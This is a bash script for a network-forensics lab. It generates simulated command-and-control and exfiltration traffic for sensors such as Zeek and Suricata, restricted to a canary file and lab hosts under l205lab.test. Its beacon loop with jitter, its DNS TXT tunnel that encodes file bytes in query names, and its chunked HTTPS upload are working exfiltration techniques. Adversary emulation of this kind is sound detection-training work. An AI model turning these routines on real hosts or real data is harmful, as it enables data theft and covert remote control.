#!/usr/bin/env bash
# L2-05 : Network forensics - lab traffic generator on SRV-LNX01 (10.10.10.30).
#
# LAB ONLY. Generates the NETWORK SHAPE of C2 and exfiltration so Zeek, Suricata, RITA and the MikroTik flows
# have something to see. It is not an implant: no persistence, no command execution, no real data.
# It only sends a CANARY file of random bytes that it creates itself, only to names under l205lab.test,
# and refuses any name that does not resolve into the attacker segment 10.10.99.0/24.
#
# Needs: DC01 zone from L2-05-Set-LabDnsZones.ps1; on Kali 10.10.99.5: L2-05-lab-sink.py (https, dns, http).
# Tools on SRV-LNX01 (Ubuntu 24.04): bash, curl, dig (package bind9-dnsutils), od, split, sha256sum.
# Snapshot first (L1-03-pve-snapshots.sh, pre_L205_<date>). Revert or delete /var/tmp/l205 afterwards.
#
# Usage (as a normal user; nothing here needs root):
#   ./L2-05-netsim.sh mkcanary 20                 # /var/tmp/l205/canary.bin, 20 MB random + marker
#   ./L2-05-netsim.sh fetch                       # HTTP GET http://10.10.99.5:8080/l205-sample.tar.gz (for carving)
#   ./L2-05-netsim.sh beacon 240 120 20           # 240 beacons, sleep 120 s, jitter +-20 %  (~8 h)
#   ./L2-05-netsim.sh dns 16384 0.5               # first 16384 bytes of the canary over DNS TXT, 0.5 s apart
#   ./L2-05-netsim.sh exfil 4 120                 # canary over HTTPS POST in 4 MB chunks, 120 s apart
#   nohup ./L2-05-netsim.sh beacon 240 120 20 > /var/tmp/l205/beacon.log 2>&1 &
#
# Every request is printed with a UTC timestamp: that file is your ground truth when you check what the
# sensors saw. Not executed by the author.
set -euo pipefail

ZONE=l205lab.test
C2=c2.$ZONE
UP=up.$ZONE
TUN=t.$ZONE
DNS=10.10.10.10
WORK=/var/tmp/l205
CANARY=$WORK/canary.bin
UA='Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0'

die() { echo "error: $*" >&2; exit 1; }
log() { echo "$(date -u +%Y-%m-%dT%H:%M:%S.%3NZ) $*"; }
need() { command -v "$1" >/dev/null 2>&1 || die "missing tool: $1"; }

guard() {   # name must end in .l205lab.test and resolve (via DC01) into 10.10.99.0/24
  local name=$1 ip
  [[ $name == *".$ZONE" ]] || die "refusing name outside $ZONE: $name"
  ip=$(dig +short +tries=1 +time=2 A "$name" @"$DNS" | tail -n 1)
  [[ $ip =~ ^10\.10\.99\.[0-9]{1,3}$ ]] || die "$name resolves to '$ip', not 10.10.99.0/24 - refusing"
  echo "$ip"
}

mkcanary() {
  local mb=${1:-20}
  [[ $mb =~ ^[0-9]+$ && $mb -le 200 ]] || die "size in MB, max 200"
  mkdir -p "$WORK"; chmod 700 "$WORK"
  { echo "L205-CANARY $(hostname -s) $(date -u +%Y%m%dT%H%M%SZ) - synthetic data, no client content"; \
    head -c "$((mb * 1024 * 1024))" /dev/urandom; } > "$CANARY"
  log "canary $CANARY $(stat -c %s "$CANARY") bytes sha256 $(sha256sum "$CANARY" | cut -c1-64)"
}

fetch() {
  local url="http://10.10.99.5:8080/l205-sample.tar.gz" out="$WORK/l205-sample.tar.gz"
  mkdir -p "$WORK"
  curl -s -o "$out" -w '%{http_code} %{size_download}\n' "$url" | while read -r code size; do
    log "fetch $url -> $code $size bytes"; done
  log "sha256 $(sha256sum "$out" | cut -c1-64)  $out"
}

beacon() {
  local n=${1:-240} sleep_s=${2:-120} jit=${3:-20} i d
  need curl; guard "$C2" >/dev/null
  for ((i = 1; i <= n; i++)); do
    # curl resolves through the system resolver (systemd-resolved -> DC01), as an implant would
    code=$(curl -sk -A "$UA" --max-time 15 -o /dev/null -w '%{http_code}' "https://$C2/v1/poll?id=srvl01" || echo 000)
    log "beacon $i/$n $C2 -> $code"
    d=$(( sleep_s * (100 - jit) / 100 + RANDOM % (sleep_s * 2 * jit / 100 + 1) ))
    sleep "$d"
  done
}

dnstun() {
  local bytes=${1:-16384} gap=${2:-0.5} i=0 hex
  need dig; [[ -f $CANARY ]] || die "run mkcanary first"
  [[ $bytes -le 65536 ]] || die "max 65536 bytes over DNS in the lab"
  log "dns tunnel start: $bytes bytes, 30 bytes per query, TXT *.s1.$TUN via $DNS"
  head -c "$bytes" "$CANARY" | od -An -v -tx1 -w30 | tr -d ' ' | while read -r hex; do
    dig +short +tries=1 +time=2 TXT "${hex}.$(printf '%04x' "$i").s1.$TUN" @"$DNS" >/dev/null || true
    i=$((i + 1))
    sleep "$gap"
  done
  log "dns tunnel end"
}

exfil() {
  local mb=${1:-4} pause=${2:-120} part
  need curl; [[ -f $CANARY ]] || die "run mkcanary first"
  guard "$UP" >/dev/null
  rm -f "$WORK"/part.*
  split -b "${mb}M" -d -a 3 "$CANARY" "$WORK/part."
  for part in "$WORK"/part.*; do
    code=$(curl -sk -A "$UA" --max-time 600 -H 'Content-Type: application/octet-stream' \
           --data-binary @"$part" -o /dev/null -w '%{http_code}' "https://$UP/v1/up" || echo 000)
    log "upload $(basename "$part") $(stat -c %s "$part") bytes -> $code"
    sleep "$pause"
  done
  rm -f "$WORK"/part.*
}

case "${1:-}" in
  mkcanary) mkcanary "${2:-20}" ;;
  fetch)    fetch ;;
  beacon)   beacon "${2:-240}" "${3:-120}" "${4:-20}" ;;
  dns)      dnstun "${2:-16384}" "${3:-0.5}" ;;
  exfil)    exfil "${2:-4}" "${3:-120}" ;;
  *) sed -n '14,22p' "$0"; exit 2 ;;
esac
